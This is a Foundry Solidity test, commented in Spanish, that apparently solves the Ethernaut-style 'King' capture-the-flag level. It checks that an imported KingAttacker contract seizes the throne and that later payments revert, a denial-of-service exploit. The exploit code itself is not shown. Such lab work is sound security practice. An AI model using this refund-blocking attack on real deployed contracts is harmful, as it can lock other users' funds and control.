// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/King.sol";
import "../src/exploits/KingAttacker.sol";

contract KingTest is Test {
    King level;
    address attacker = makeAddr("attacker");
    address kingOwner = makeAddr("kingOwner");

    function setUp() public {
        // El rey inicial es una cuenta normal (puede recibir ETH)
        vm.deal(kingOwner, 1 ether);
        vm.prank(kingOwner);
        level = new King{value: 1 ether}(); // prize = 1 ether
        vm.deal(attacker, 2 ether);
    }

    function test_Exploit() public {
        vm.startPrank(attacker);
        KingAttacker atk = new KingAttacker();
        atk.attack{value: 1 ether}(payable(address(level)));
        vm.stopPrank();

        assertEq(level._king(), address(atk), "no somos King");

        // Ahora nadie puede destronar: enviar al King revierte (no puede pagar al rey atacante)
        address rival = makeAddr("rival");
        vm.deal(rival, 3 ether);
        vm.prank(rival);
        (bool ok,) = address(level).call{value: 2 ether}("");
        assertFalse(ok, "el trono deberia estar bloqueado");
    }
}
